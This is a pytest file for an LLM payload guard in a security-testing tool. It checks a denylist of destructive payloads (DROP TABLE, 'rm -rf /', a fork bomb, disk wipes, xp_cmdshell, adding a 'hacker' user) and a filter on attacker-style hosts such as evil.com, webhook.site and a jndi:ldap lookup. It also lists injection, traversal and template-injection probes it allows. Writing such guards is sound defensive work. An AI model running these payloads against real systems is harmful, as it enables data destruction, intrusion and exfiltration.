"""Payload safety filters: destructive denylist and external-host restriction."""

from __future__ import annotations

import pytest

from chaos_kitten.llm.guards import (
    destructive_reason,
    external_host_reason,
    has_forbidden_control_chars,
)


@pytest.mark.parametrize(
    "payload",
    [
        "'; DROP TABLE users;--",
        "1; delete from orders",
        "'; TRUNCATE accounts--",
        "1; ALTER TABLE users ADD x int",
        "'; INSERT INTO users VALUES (1)--",
        "1; UPDATE users SET role='admin'",
        "'; shutdown--",
        "; rm -rf /",
        "| rm -fr ~",
        "format c:",
        "mkfs.ext4 /dev/sda1",
        ":(){ :|:& };:",
        "gopher://127.0.0.1:6379/_FLUSHALL",
        "%27%3B%20DROP%20TABLE%20x--",  # URL-encoded
        "%2527%253B%2520drop%2520table%2520x",  # double-encoded
        "1;dRoP/**/table/**/x",  # mixed case + comments
        "db.users.drop()",
        "'; EXEC xp_cmdshell 'dir'--",
        "1' AND SLEEP(30)--",
        "1 AND BENCHMARK(50000000,MD5(1))",
        "; dd if=/dev/zero of=/dev/sda",
        "; echo x > /etc/passwd",
        "\uff24\uff32\uff2f\uff30 TABLE users",  # fullwidth homoglyphs (NFKC)
        "SET @s=0x44524f50; PREPARE st FROM @s; EXECUTE st;",
        "'; EXEC('sel'+'ect 1')--",
        "\r\nCONFIG SET dir /var/www\r\n",
        "| net user hacker P@ss /add",
    ],
)
def test_destructive_payloads_are_flagged(payload: str) -> None:
    assert destructive_reason(payload) is not None


@pytest.mark.parametrize(
    "payload",
    [
        "'",
        "' OR '1'='1",
        "1' AND '1'='2",
        "' UNION SELECT NULL,NULL--",
        "1 AND updatexml(1,concat(0x7e,version()),1)",
        "{{7*1337}}",
        ";echo ck$((7*191))",
        "../../../../etc/passwd",
        "..\\..\\windows\\win.ini",
        "<script>alert(1)</script>",
        "1' AND SLEEP(5)--",
        "; id > /dev/null",
        "deleted_at",
    ],
)
def test_benign_test_payloads_pass_denylist(payload: str) -> None:
    assert destructive_reason(payload) is None


@pytest.mark.parametrize(
    "payload",
    [
        "http://evil.com/x",
        "https://attacker.io",
        "//evil.com/redirect",
        "https://example.com@evil.com/",
        "http://example.com.evil.com/",
        "http://10.0.0.5/admin",
        "http://192.168.1.1/",
        "8.8.8.8",
        "http://2130706433/",
        "http://intranet/",
        "${jndi:ldap://evil.com/a}",
        "x.burpcollaborator.net",
        "abc.oastify.com",
        "https://webhook.site/abc",
        "admin@evil.io",
        "http%3A%2F%2Fevil.com",
        "http://[2001:db8::1]/",
    ],
)
def test_external_hosts_are_rejected(payload: str) -> None:
    assert external_host_reason(payload) is not None


@pytest.mark.parametrize(
    "payload",
    [
        "http://example.com/",
        "https://sub.example.org/path",
        "http://canary.invalid/x",
        "http://foo.test/",
        "http://127.0.0.1:8080/admin",
        "http://localhost/",
        "http://169.254.169.254/latest/meta-data/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://[::1]/",
        "http://[fd00:ec2::254]/",
        "file:///etc/passwd",
        "..//..//etc//passwd",
        "....//....//etc/passwd",
        '{"$ne": null}',
        "a[0]",
        "user@example.com",
        "javascript:alert(document.domain)",
        "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
    ],
)
def test_reserved_hosts_are_allowed(payload: str) -> None:
    assert external_host_reason(payload) is None


def test_explicitly_allowed_hosts() -> None:
    assert external_host_reason("http://api.shop.local/", ["api.shop.local"]) is None
    assert external_host_reason("http://a.b.shop.local/", ["*.shop.local"]) is None
    assert external_host_reason("http://other.local/", ["api.shop.local"]) is not None


def test_control_characters() -> None:
    assert has_forbidden_control_chars("a\x00b")
    assert has_forbidden_control_chars("a‮b")
    assert not has_forbidden_control_chars("a\r\nSet-Cookie: x=1\tb")
